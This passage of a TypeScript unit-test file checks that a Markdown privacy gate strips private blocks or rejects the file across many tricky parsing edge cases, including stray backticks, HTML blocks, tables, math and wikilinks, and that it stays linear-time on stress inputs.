			// 45A1-3: stray backticks never cross list-item, heading, frontmatter, or empty-quote boundaries
			const listItemStrayTick = [
				'- press ` to open',
				'- run `foo` <!-- gitweave:private -->token abc<!-- /gitweave:private --> then `bar`',
			].join('\n');
			const listStrayRes = evaluatePrivacyGate('n.md', listItemStrayTick, gate);
			expect(listStrayRes.allowed).toBe(true);
			expect(listStrayRes.strippedBlockCount).toBe(1);
			expect(listStrayRes.transformedContent).not.toContain('token abc');

			const fmStrayTick = [
				'---',
				'title: "press `"',
				'---',
				'run `foo` <!-- gitweave:private -->token abc<!-- /gitweave:private --> `bar`',
			].join('\n');
			const fmStrayRes = evaluatePrivacyGate('n.md', fmStrayTick, gate);
			expect(fmStrayRes.allowed).toBe(true);
			expect(fmStrayRes.strippedBlockCount).toBe(1);
			expect(fmStrayRes.transformedContent).not.toContain('token abc');

			const privateListStrayTickLeak = ['%%private', '- a stray ` tick', '- use `%%` here', 'secret', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', privateListStrayTickLeak, gate).allowed).toBe(false);

			// 45A1-4: stray backtick before HTML comment block cannot hide comment opener before fence
			const strayTickBeforeHtmlComment = [
				'stray ` tick',
				'<!-- draft',
				'```',
				'<!-- gitweave:private -->',
				'secret',
				'<!-- /gitweave:private -->',
				'```',
				'-->',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', strayTickBeforeHtmlComment, gate).allowed).toBe(false);

			// 46A1-1: non-interrupting inline HTML (<K, V>, <b>), ordered `2)`, and `>` after lazy quote never create false paragraph boundaries
			const genericAngleOuter = ['Use `Map', '<K, V>` %%private secret%% and `x`'].join('\n');
			const genericAngleRes = evaluatePrivacyGate('n.md', genericAngleOuter, gate);
			expect(genericAngleRes.allowed).toBe(true);
			expect(genericAngleRes.strippedBlockCount).toBe(1);
			expect(genericAngleRes.transformedContent).not.toContain('secret');

			const inlineBoldPrivateLeak = ['%%private', 'a ` b', '<b>c</b> %% secret %% d ` e', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', inlineBoldPrivateLeak, gate).allowed).toBe(false);

			const orderedTwoOuter = ['Use `foo', '2) bar` %%private secret%% and `x`'].join('\n');
			const orderedTwoRes = evaluatePrivacyGate('n.md', orderedTwoOuter, gate);
			expect(orderedTwoRes.allowed).toBe(true);
			expect(orderedTwoRes.strippedBlockCount).toBe(1);
			expect(orderedTwoRes.transformedContent).not.toContain('secret');

			const lazyQuoteRejoin = ['> foo', 'lazy `', '> close` %%private secret%% `x`'].join('\n');
			const lazyQuoteRes = evaluatePrivacyGate('n.md', lazyQuoteRejoin, gate);
			expect(lazyQuoteRes.allowed).toBe(true);
			expect(lazyQuoteRes.strippedBlockCount).toBe(1);
			expect(lazyQuoteRes.transformedContent).not.toContain('secret');

			// 46A1-2: private paragraph start quote depth captured on first content line after blank line
			const quotedAfterBlankPrivateLeak = ['%%private', '', '> a ` b', '> c %% secret %% d ` e', '%%'].join('\n');
			expect(evaluatePrivacyGate('n.md', quotedAfterBlankPrivateLeak, gate).allowed).toBe(false);

			// 46A1-3: top-level indented code backtick never shifts following paragraph, and private close preserves multi-line safeguard
			const indentedCodeBeforePrivate = ['text', '', '    `x', 'a ` %%private A%% ` %%private S%% ` b'].join('\n');
			const indentedCodeRes = evaluatePrivacyGate('n.md', indentedCodeBeforePrivate, gate);
			expect(!indentedCodeRes.allowed || !indentedCodeRes.transformedContent.includes('S')).toBe(true);

			// 46A1-4: backtick inside inline HTML tag attribute or autolink never opens a false code span
			const htmlAttrBacktick = '<a title="`">x</a> %%private S%% `y`';
			const htmlAttrRes = evaluatePrivacyGate('n.md', htmlAttrBacktick, gate);
			expect(htmlAttrRes.allowed).toBe(true);
			expect(htmlAttrRes.strippedBlockCount).toBe(1);
			expect(htmlAttrRes.transformedContent).not.toContain('S');

			// 46A1-5: O(N) runtime with 3,000 consecutive inline private blocks + code spans in one paragraph
			const manyInlineLines = Array.from({ length: 3000 }, () => '%%private x%% `y`').join('\n');
			const startMs = Date.now();
			const manyRes = evaluatePrivacyGate('n.md', manyInlineLines, gate);
			const elapsedMs = Date.now() - startMs;
			expect(manyRes.allowed).toBe(true);
			expect(manyRes.strippedBlockCount).toBe(3000);
			expect(elapsedMs).toBeLessThan(500);

			// 47A1-1: list-item 4-space continuation paragraph strips private block instead of misclassifying as indented code
			const listItemIndentedPara = ['- item', '', '    `a', '    b` %%private secret%% `c`'].join('\n');
			const listIndentedRes = evaluatePrivacyGate('n.md', listItemIndentedPara, gate);
			expect(listIndentedRes.allowed).toBe(true);
			expect(listIndentedRes.strippedBlockCount).toBe(1);
			expect(listIndentedRes.transformedContent).not.toContain('secret');

			// 47A1-2: `2.` plus fence mid-paragraph does not interrupt paragraph or clear safeguard
			const orderedTwoFence = ['foo `a', '2. ```', 'b` %%private secret%% `c`'].join('\n');
			const orderedTwoFenceRes = evaluatePrivacyGate('n.md', orderedTwoFence, gate);
			expect(orderedTwoFenceRes.allowed).toBe(true);
			expect(orderedTwoFenceRes.strippedBlockCount).toBe(1);
			expect(orderedTwoFenceRes.transformedContent).not.toContain('secret');

			// 47A1-3: backslash-escaped `\<` is not parsed as HTML tag, so backtick pairs cleanly and strips secret
			const escapedAngleTag = '\\<a title="`"> ` %%private secret%% `c`';
			const escapedAngleRes = evaluatePrivacyGate('n.md', escapedAngleTag, gate);
			expect(escapedAngleRes.allowed).toBe(true);
			expect(escapedAngleRes.strippedBlockCount).toBe(1);
			expect(escapedAngleRes.transformedContent).not.toContain('secret');

			// 47A1-4: multi-line HTML tag inside blockquote strips `>` prefixes on continuation lines
			const quotedMultilineTag = ['> <a', '> title="`"> %%private secret%% `c`'].join('\n');
			const quotedTagRes = evaluatePrivacyGate('n.md', quotedMultilineTag, gate);
			expect(quotedTagRes.allowed).toBe(true);
			expect(quotedTagRes.strippedBlockCount).toBe(1);
			expect(quotedTagRes.transformedContent).not.toContain('secret');

			// 47A1-5: private backtick analyzer skips HTML comments `<!-- \` -->` so `` `a %% b` `` fails closed
			const commentTickInPrivate = ['%%private <!-- ` --> `a %% b` secret %%', '', 'Use `%%` here'].join('\n');
			expect(evaluatePrivacyGate('n.md', commentTickInPrivate, gate).allowed).toBe(false);

			// 47A1-6: single-line repeated closes + trailing backtick and repeated unclosed `<?` stay O(N)
			const singleLineManyCloses = `${Array.from({ length: 2000 }, () => '%%private x%%').join(' ')} \`tail\``;
			const singleLineStart = Date.now();
			const singleLineRes = evaluatePrivacyGate('n.md', singleLineManyCloses, gate);
			expect(singleLineRes.allowed).toBe(true);
			expect(singleLineRes.strippedBlockCount).toBe(2000);
			expect(Date.now() - singleLineStart).toBeLessThan(500);

			const unclosedPiStress = `${Array.from({ length: 2000 }, () => 'a <? b').join('\n')}\n%%private s%%`;
			const unclosedPiStart = Date.now();
			const unclosedPiRes = evaluatePrivacyGate('n.md', unclosedPiStress, gate);
			expect(unclosedPiRes.allowed).toBe(true);
			expect(unclosedPiRes.strippedBlockCount).toBe(1);
			expect(Date.now() - unclosedPiStart).toBeLessThan(500);

			// 47A1-7: raw HTML blocks (Type 6 & Type 7) fail closed on backtick-wrapped private markers and never open false fences
			expect(evaluatePrivacyGate('n.md', '<div>rock `n %%private secret%% roll`</div>', gate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', ['<div>', '```js', '</div>', '', '%%private', 'secret', '%%', '```js', 'code', '```'].join('\n'), gate)
					.transformedContent,
			).not.toContain('secret');

			// 47A1-extra: 4-space fences inside wide list items, list-stack preservation after fence-first items, and Setext + link-ref-def parity
			expect(
				evaluatePrivacyGate('n.md', ['10. foo', '', '    ```', '    %%private', '    secret', '    %%', '    ```'].join('\n'), gate)
					.allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					['10. ```', '    ```', '    `open', '    %%private', '    secret', '    %%', '    close`'].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					['%%private', 'secret', '%%', '2. ```', '   %%private', '   inner', '   %%', '   ```'].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					['-', '  `open', '  %%private', '  secret', '  %%', '  close`'].join('\n'),
					gate,
				).allowed,
			).toBe(false);

			// 48A1-1: HTML block inside a list item ends when an outdented line exits the list item
			const htmlBlockListExit = [
				'- <div>',
				'```',
				'code',
				'',
				'```',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'```',
				'x',
				'```',
			].join('\n');
			const listExitRes = evaluatePrivacyGate('n.md', htmlBlockListExit, gate);
			expect(listExitRes.allowed).toBe(true);
			expect(listExitRes.strippedBlockCount).toBe(1);
			expect(listExitRes.transformedContent).not.toContain('secret');

			// 48A1-2: blank lines inside private regions never clear Type 1-5 HTML blocks, and end conditions inside/after private regions stay synced
			const preBlankPrivate = [
				'<pre>',
				'<!-- gitweave:private -->',
				'a',
				'',
				'b',
				'<!-- /gitweave:private -->',
				'```',
				'<!-- gitweave:private -->secret2<!-- /gitweave:private -->',
				'```',
				'</pre>',
			].join('\n');
			const preBlankRes = evaluatePrivacyGate('n.md', preBlankPrivate, gate);
			expect(preBlankRes.allowed).toBe(true);
			expect(preBlankRes.strippedBlockCount).toBe(2);
			expect(preBlankRes.transformedContent).not.toContain('secret2');

			const preCloseInPrivate = [
				'<pre>',
				'<!-- gitweave:private -->secret</pre><!-- /gitweave:private -->',
				'```',
				'<!-- gitweave:private -->s2<!-- /gitweave:private -->',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', preCloseInPrivate, gate).allowed).toBe(false);

			const preCloseAfterPrivate = [
				'<pre>',
				'<!-- gitweave:private -->',
				'secret1',
				'<!-- /gitweave:private --></pre>',
				'```',
				'<!-- gitweave:private -->example<!-- /gitweave:private -->',
				'```',
				'<!-- gitweave:private -->secret2<!-- /gitweave:private -->',
			].join('\n');
			const preAfterRes = evaluatePrivacyGate('n.md', preCloseAfterPrivate, gate);
			expect(preAfterRes.allowed).toBe(true);
			expect(preAfterRes.strippedBlockCount).toBe(2);
			expect(preAfterRes.transformedContent).not.toContain('secret1');
			expect(preAfterRes.transformedContent).not.toContain('secret2');

			// 48A1-3: Type 2 (comment) HTML blocks fail closed on backtick-wrapped private markers and never suppress Type 7 blocks after -->
			expect(
				evaluatePrivacyGate('n.md', '<!-- note --> `<!-- gitweave:private -->secret<!-- /gitweave:private -->`', gate)
					.allowed,
			).toBe(false);
			const commentThenType7 = [
				'<!--',
				'foo',
				'-->',
				'<span>',
				'```',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'```',
				'</span>',
			].join('\n');
			const commentType7Res = evaluatePrivacyGate('n.md', commentThenType7, gate);
			expect(commentType7Res.allowed).toBe(true);
			expect(commentType7Res.strippedBlockCount).toBe(1);
			expect(commentType7Res.transformedContent).not.toContain('secret');

			// 48A1-4: standalone Type 7 line directly after a stripped private line fails closed on subsequent fenced or backtick markers
			const strippedBeforeType7 = [
				'foo',
				'<!-- gitweave:private -->x<!-- /gitweave:private -->',
				'<span>',
				'```',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'```',
				'</span>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', strippedBeforeType7, gate).allowed).toBe(false);
			const obsidianStrippedBeforeType7 = [
				'%%private b%%',
				'<span>',
				'```',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'```',
				'</span>',
			].join('\n');
			const obsType7Res = evaluatePrivacyGate('n.md', obsidianStrippedBeforeType7, gate);
			expect(obsType7Res.allowed ? obsType7Res.transformedContent : '').not.toContain('secret');

			// 48A1-5: HTML block start rejected while comment is open sets fail-closed guard on later fences
			const htmlBlockUnderOpenComment = [
				'foo <!-- bar',
				'',
				'<pre>',
				'-->',
				'```',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'```',
				'</pre>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', htmlBlockUnderOpenComment, gate).allowed).toBe(false);

			// 48A1-6: exact-position quote cache lets nested earlier valid tag match while staying strictly O(N)
			const nestedQuoteTag = `<a b='<c d="\`"> ' e=" \`x\` <!-- gitweave:private -->secret<!-- /gitweave:private --> \`y`;
			const nestedQuoteRes = evaluatePrivacyGate('n.md', nestedQuoteTag, gate);
			expect(nestedQuoteRes.allowed).toBe(true);
			expect(nestedQuoteRes.strippedBlockCount).toBe(1);
			expect(nestedQuoteRes.transformedContent).not.toContain('secret');

			const nestedQuoteStress = `${Array.from({ length: 1500 }, () => `<a b='`).join('')}${Array.from({ length: 1500 }, () => `' e="`).join('')}\n%%private s%%`;
			const nestedQuoteT0 = Date.now();
			const nestedQuoteStressRes = evaluatePrivacyGate('n.md', nestedQuoteStress, gate);
			expect(nestedQuoteStressRes.allowed).toBe(true);
			expect(Date.now() - nestedQuoteT0).toBeLessThan(500);

			// 48A1-7: backticks inside inline link destinations/titles fail closed on later code-span private markers (outer and private)
			const linkDestTick = '[a](x`y) `b` <!-- gitweave:private -->secret<!-- /gitweave:private --> `c';
			expect(evaluatePrivacyGate('n.md', linkDestTick, gate).allowed).toBe(false);
			const linkTitleTick = '[a](url "x`y") `b` <!-- gitweave:private -->secret<!-- /gitweave:private --> `c';
			expect(evaluatePrivacyGate('n.md', linkTitleTick, gate).allowed).toBe(false);
			const privateLinkTick = ['%%private [a](x`y) `%%` secret %%', '', 'Use `%%` here'].join('\n');
			expect(evaluatePrivacyGate('n.md', privateLinkTick, gate).allowed).toBe(false);

			// 48A1-8: lowercase <![cdata[ does not interrupt paragraphs or trigger false Type 7 HTML blocks (preventing fence parity flip)
			const lowerCdataFlip = [
				'foo',
				'<![cdata[',
				'<span>',
				'```',
				'code',
				'',
				'```',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'```',
				'x',
				'```',
			].join('\n');
			const lowerCdataFlipRes = evaluatePrivacyGate('n.md', lowerCdataFlip, gate);
			expect(lowerCdataFlipRes.allowed).toBe(true);
			expect(lowerCdataFlipRes.strippedBlockCount).toBe(1);
			expect(lowerCdataFlipRes.transformedContent).not.toContain('secret');

			// 49A1-1: GFM table pipe splits code spans across cells; paired private blocks or piped spans fail closed
			const gfmTableLeak = [
				'| a | b | c |',
				'|---|---|---|',
				'| ` | <!-- gitweave:private -->secret<!-- /gitweave:private --> | ` |',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', gfmTableLeak, gate).allowed).toBe(false);
			const gfmTableObsOpen = [
				'| a | b | c |',
				'|---|---|---|',
				'| ` | %%private | ` |',
				'secret',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', gfmTableObsOpen, gate).allowed).toBe(false);

			// 49A1-2: lines starting with private HTML markers act as Type 2 HTML blocks; backtick-wrapped tails fail closed
			expect(
				evaluatePrivacyGate(
					'n.md',
					'<!-- gitweave:private -->a<!-- /gitweave:private --> `<!-- gitweave:private -->secret<!-- /gitweave:private -->`',
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'a',
						'<!-- /gitweave:private --> `<!-- gitweave:private -->secret<!-- /gitweave:private -->`',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);

			// 49A1-3: inline <!-- carried across blank lines sets sticky ambiguity across blank lines (Scenario A & B)
			const stickyPreAcrossBlank = [
				'text <!-- open',
				'',
				'<pre>',
				'',
				'--> `<!-- gitweave:private -->secret<!-- /gitweave:private -->`',
				'</pre>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', stickyPreAcrossBlank, gate).allowed).toBe(false);
			const staleCommentTick = [
				'a <!-- b',
				'',
				'd ` e --> f ` <!-- gitweave:private -->secret<!-- /gitweave:private --> `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', staleCommentTick, gate).allowed).toBe(false);

			// 49A1-4: backticks inside full reference link labels `][label]` fail closed in outer & private analyzers
			const refLinkLabelOuter = [
				'[foo][`x] `a` <!-- gitweave:private -->secret<!-- /gitweave:private --> `',
				'',
				'[`x]: /url',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', refLinkLabelOuter, gate).allowed).toBe(false);
			const refLinkLabelPrivate = ['%%private [foo][`x] `%%` secret %%', '', 'Use `%%` here'].join('\n');
			expect(evaluatePrivacyGate('n.md', refLinkLabelPrivate, gate).allowed).toBe(false);

			// 49A1-5: adversarial repeated `](` bare link destination scan is capped at 32 parens and stays strictly O(N)
			const repeatedLinkStress = `${']('.repeat(50000)}\`\n%%private s%%`;
			const linkStressT0 = Date.now();
			const linkStressRes = evaluatePrivacyGate('n.md', repeatedLinkStress, gate);
			expect(linkStressRes.allowed).toBe(true);
			expect(linkStressRes.strippedBlockCount).toBe(1);
			expect(Date.now() - linkStressT0).toBeLessThan(500);

			// 49A1-6: blank line inside private block ending Type 6/7 HTML block preserves desync fail-closed guard
			const type67PrivateBlankDesync = [
				'<div>',
				'<!-- gitweave:private -->',
				'hidden',
				'',
				'<!-- /gitweave:private -->',
				'`<!-- gitweave:private -->example<!-- /gitweave:private -->`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', type67PrivateBlankDesync, gate).allowed).toBe(false);

			// 50A1-1: pipe-crossing span or inline tag without a marker still flags parity shift for later spans
			const pipedParityShift = [
				'| A | B |',
				'| --- | --- |',
				'| a ` b | `c` <!-- gitweave:private --> s `d` secret <!-- /gitweave:private --> e ` |',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pipedParityShift, gate).allowed).toBe(false);
			const pipedTagParityShift = [
				'| A | B |',
				'| --- | --- |',
				'| <a title="x | y ` z"> c` <!-- gitweave:private --> s `d` secret <!-- /gitweave:private --> e ` |',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pipedTagParityShift, gate).allowed).toBe(false);
			const pipedTagPrivate = [
				'%%private <a title="x | y ` z"> `%%` secret %%',
				'',
				'Use `%%` here',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pipedTagPrivate, gate).allowed).toBe(false);

			// 50A1-2: NBSP-only lines are not CommonMark blank lines and never terminate Type 6/7 HTML blocks
			const nbspInDiv = [
				'<div>',
				'\u00a0',
				'```',
				'<!-- gitweave:private -->',
				'secret',
				'<!-- /gitweave:private -->',
				'```',
			].join('\n');
			const nbspRes = evaluatePrivacyGate('n.md', nbspInDiv, gate);
			expect(nbspRes.allowed).toBe(true);
			expect(nbspRes.strippedBlockCount).toBe(1);
			expect(nbspRes.transformedContent).not.toContain('secret');

			// 50A1-3: U+2028 / U+2029 with private markers fail closed instead of inventing synthetic line breaks
			const lineSepFence = [
				'foo\u2028```',
				'<!-- gitweave:private -->',
				'secret',
				'<!-- /gitweave:private -->',
				'```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lineSepFence, gate).allowed).toBe(false);

			// 50A1-4: backticks inside $...$ math shift parity fail closed in outer & private analyzers and stay O(N)
			const mathTickLeak =
				'$\\text{`a\'}$ `c` <!-- gitweave:private --> s `d` secret <!-- /gitweave:private --> and $\\text{`b\'}$';
			expect(evaluatePrivacyGate('n.md', mathTickLeak, gate).allowed).toBe(false);
			const mathTickPrivate = ['%%private $\\text{`a\'}$ `%%` secret %%', '', 'Use `%%` here'].join('\n');
			expect(evaluatePrivacyGate('n.md', mathTickPrivate, gate).allowed).toBe(false);
			const mathStress = `${'$ '.repeat(30000)}\`\n%%private s%%`;
			const mathStressT0 = Date.now();
			expect(evaluatePrivacyGate('n.md', mathStress, gate).allowed).toBe(true);
			expect(Date.now() - mathStressT0).toBeLessThan(500);

			// 50A1-5: <source> starts a Type 6 HTML block (GFM 0.29 parity) so following fence does not hide private blocks
			const sourceTagBlock = [
				'<source src="a.mp4"> text',
				'```',
				'<!-- gitweave:private -->',
				'secret',
				'<!-- /gitweave:private -->',
				'```',
			].join('\n');
			const sourceRes = evaluatePrivacyGate('n.md', sourceTagBlock, gate);
			expect(sourceRes.allowed).toBe(true);
			expect(sourceRes.strippedBlockCount).toBe(1);
			expect(sourceRes.transformedContent).not.toContain('secret');

			// 51A1-1: multi-line HTML tag hiding a backtick in a GFM table sets parity flag (outer & private)
			const multilineTagTable = [
				'h1 | h2',
				'-- | --',
				'r <a',
				't="`"> `y <!-- gitweave:private --> ` z',
				'secret',
				'',
				'h1 | h2',
				'-- | --',
				'r <a',
				't="`"> `y <!-- /gitweave:private --> ` z',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', multilineTagTable, gate).allowed).toBe(false);
			const multilineTagPrivate = ['%%private <a\nt="`"> `%%` secret %%', '', 'Use `%%` here'].join('\n');
			expect(evaluatePrivacyGate('n.md', multilineTagPrivate, gate).allowed).toBe(false);

			// 51A1-2: list item starting with NBSP interrupts a paragraph (no indented-code desync)
			const nbspListInterrupt = [
				'text',
				'-    \u00a0x',
				'',
				'     <div>',
				'     ` <!-- gitweave:private --> `',
				'     secret',
				'     ` <!-- /gitweave:private --> `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', nbspListInterrupt, gate).allowed).toBe(false);

			// 51A1-3: URI autolink containing NBSP is recognized per CommonMark §6.5 and private block is stripped cleanly
			const nbspAutolink = [
				'<http://a\u00a0`> <!-- gitweave:private --> `z`',
				'secret',
				'',
				'<http://a\u00a0`> <!-- /gitweave:private --> `z`',
			].join('\n');
			const nbspAutoRes = evaluatePrivacyGate('n.md', nbspAutolink, gate);
			expect(nbspAutoRes.allowed).toBe(true);
			expect(nbspAutoRes.strippedBlockCount).toBe(1);
			expect(nbspAutoRes.transformedContent).not.toContain('secret');

			// 51A1-4: math opener directly after escaped \$ is detected (outer & private)
			const escapedDollarMath = [
				'\\$$a`b$ <!-- gitweave:private --> `x`',
				'secret',
				'',
				'\\$$a`b$ <!-- /gitweave:private --> `x`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', escapedDollarMath, gate).allowed).toBe(false);
			const escapedDollarPrivate = ['%%private \\$$a`b$ `%%` secret %%', '', 'Use `%%` here'].join('\n');
			expect(evaluatePrivacyGate('n.md', escapedDollarPrivate, gate).allowed).toBe(false);

			// 51A1-5: zero-padded 01. interrupts a paragraph per cmark
			const zeroPaddedOrdered = [
				'text',
				'01. x',
				'',
				'    <div>',
				'    ` <!-- gitweave:private --> `',
				'    secret',
				'    ` <!-- /gitweave:private --> `',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', zeroPaddedOrdered, gate).allowed).toBe(false);

			// 51A1-6: backtick inside [[wikilink]] flags parity shift and repeated [[ stays strictly O(N)
			const wikilinkTick = [
				'[[a`b]] <!-- gitweave:private --> `x`',
				'secret',
				'',
				'[[a`b]] <!-- /gitweave:private --> `x`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', wikilinkTick, gate).allowed).toBe(false);
			const wikilinkStress = `${'[['.repeat(50000)}\`]]\n%%private s%%`;
			const wlT0 = Date.now();
			expect(evaluatePrivacyGate('n.md', wikilinkStress, gate).allowed).toBe(true);
			expect(Date.now() - wlT0).toBeLessThan(500);

			// 52A1-1: %% comments inside HTML private regions fail closed on backtick parity ambiguity
			const pctInHtmlPrivate =
				'a <!-- gitweave:private --> %% ` %% ` <!-- /gitweave:private --> ` secret <!-- /gitweave:private --> ` z';
			expect(evaluatePrivacyGate('n.md', pctInHtmlPrivate, gate).allowed).toBe(false);

			// 52A1-2: dropped private paragraph chunks preserve unmatched backtick state across non-blank boundaries (Case A & B)
			const droppedPrivateListCont = [
				'<!-- gitweave:private -->',
				'1.    a `',
				'    - x ` y ` <!-- /gitweave:private --> ` secret <!-- /gitweave:private --> ` z',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', droppedPrivateListCont, gate).allowed).toBe(false);

			const droppedPrivateIndentedFence = [
				'p <!-- gitweave:private --> a `',
				'    ```',
				'    ```',
				'x ` y ` <!-- /gitweave:private --> ` secret <!-- /gitweave:private --> ` z',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', droppedPrivateIndentedFence, gate).allowed).toBe(false);

			// 52A1-3: GFM bare-URL autolinks containing a backtick flag parity shift (outer & private) and stay O(N)
			const bareUrlTick =
				'See https://example.com/`x <!-- gitweave:private --> ` secret ` <!-- /gitweave:private --> ` end';
			expect(evaluatePrivacyGate('n.md', bareUrlTick, gate).allowed).toBe(false);
			const bareUrlPrivate = [
				'%%private https://example.com/`x `%%` secret %%',
				'',
				'Use `%%` here',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', bareUrlPrivate, gate).allowed).toBe(false);
			const bareUrlStress = `${'https://example.com/a '.repeat(20000)}\n%%private s%%`;
			const urlT0 = Date.now();
			expect(evaluatePrivacyGate('n.md', bareUrlStress, gate).allowed).toBe(true);
			expect(Date.now() - urlT0).toBeLessThan(500);

			// 52A1-4: cross-line bare %% closer fails closed even when the span also contains an HTML private marker
			const mixedMarkerBareClose = [
				'`%%private`',
				'secret',
				'`<!-- gitweave:private --> %%`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', mixedMarkerBareClose, gate).allowed).toBe(false);

			// 53A1-1: backticks inside an indented pseudo-fence opened mid-paragraph inside a private block fail closed
			const pseudoFenceTickInPrivate = [
				'Note <!-- gitweave:private -->text',
				'        ~~~',
				'        `b',
				'        ~~~',
				'x <!-- /gitweave:private -->` <!-- gitweave:private -->` secret `<!-- /gitweave:private -->`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoFenceTickInPrivate, gate).allowed).toBe(false);

			// 53A1-2: non-backtick constructs opened inside a private block crossing close to swallow a public backtick fail closed,
			// while benign unclosed private `$5` followed by public code still strips cleanly
			const htmlTagCrossClose =
				'Note <!-- gitweave:private --><a title="<!-- /gitweave:private -->`"> <!-- gitweave:private -->` secret `<!-- /gitweave:private -->`';
			expect(evaluatePrivacyGate('n.md', htmlTagCrossClose, gate).allowed).toBe(false);

			const mathCrossClose =
				'Note <!-- gitweave:private -->$5<!-- /gitweave:private -->`$ <!-- gitweave:private -->` secret `<!-- /gitweave:private -->`';
			expect(evaluatePrivacyGate('n.md', mathCrossClose, gate).allowed).toBe(false);

			const commentCrossClose =
				'Note %%private <!-- %% ` --> %%private` secret `%%';
			expect(evaluatePrivacyGate('n.md', commentCrossClose, gate).allowed).toBe(false);

			const benignDollarPrivate = 'Note <!-- gitweave:private -->$5<!-- /gitweave:private --> and `code`';
			const benignDollarRes = evaluatePrivacyGate('n.md', benignDollarPrivate, gate);
			expect(benignDollarRes.allowed).toBe(true);
			expect(benignDollarRes.strippedBlockCount).toBe(1);
			expect(benignDollarRes.transformedContent).not.toContain('$5');

			// 53A1-3: digit-prefixed protocol URLs (`1https://...`) still trigger bare-autolink backtick check
			const digitPrefixedUrl =
				'1https://example.com/`<!-- gitweave:private -->` secret `<!-- /gitweave:private -->`';
			expect(evaluatePrivacyGate('n.md', digitPrefixedUrl, gate).allowed).toBe(false);

			// 54A1-1: pseudo-fence detection tracks explicit privateParaOpen across opener-only first lines,
			// consecutive pseudo-fences, blank-line-then-body inside pseudo-fences, and lazy blockquote continuations
			const openerOnlyPseudoFence = [
				'%%private',
				'    ~~~',
				'    a ` b',
				'    ~~~',
				'%% `%%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', openerOnlyPseudoFence, gate).allowed).toBe(false);

			const secondPseudoFenceInPara = [
				'%%private',
				'    ~~~',
				'    clean',
				'    ~~~',
				'    ~~~',
				'    a ` b',
				'    ~~~',
				'%% `%%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', secondPseudoFenceInPara, gate).allowed).toBe(false);

			const lazyQuotePseudoFence = [
				'> %%private text',
				'    ~~~',
				'    a ` b',
				'    ~~~',
				'%% `%%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lazyQuotePseudoFence, gate).allowed).toBe(false);

			const blankInsidePseudoFenceThenTick = [
				'%%private',
				'    ~~~',
				'',
				'foo ` bar',
				'    ~~~',
				'%% `%%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', blankInsidePseudoFenceThenTick, gate).allowed).toBe(false);

			// 54A1-2: pseudo-fence preserves parity tokens from earlier private paragraph chunks before dropping them
			const pseudoFenceDropsHtmlOpener = [
				'%%private see <a title="x',
				'    ~~~',
				'    y',
				'    ~~~',
				'%% `"> %%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', pseudoFenceDropsHtmlOpener, gate).allowed).toBe(false);

			// 54A1-3: crossing check inherits private paragraph quote depth and base indent on lazy close lines
			const lazyCloseBlockquoteTag = [
				'%%private',
				'',
				'> <a',
				'> href="q',
				'%% `"> %%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lazyCloseBlockquoteTag, gate).allowed).toBe(false);

			const outerInterruptedToQuoteTag = [
				'hello %%private',
				'> <a',
				'> href="q',
				'%% `"> %%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerInterruptedToQuoteTag, gate).allowed).toBe(false);

			// 54A1-4: crossing scan skips same-line code spans, does not jump over `$` openers,
			// and skips multi-line private constructs closing on a later private line
			const currencyThenMathCrossClose = [
				'%%private costs $5 and $x',
				'%% `$ %%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', currencyThenMathCrossClose, gate).allowed).toBe(false);

			const codeSpanCommentThenTagCrossClose = [
				'%%private use `<!--` <a title="--> x',
				'%% `"> %%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', codeSpanCommentThenTagCrossClose, gate).allowed).toBe(false);

			const multilineClosedTagThenRealOpener = [
				'%%private <a title="',
				'<!-- "> <b title="x',
				'-->',
				'%% `"> %%private` SECRET `%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', multilineClosedTagThenRealOpener, gate).allowed).toBe(false);

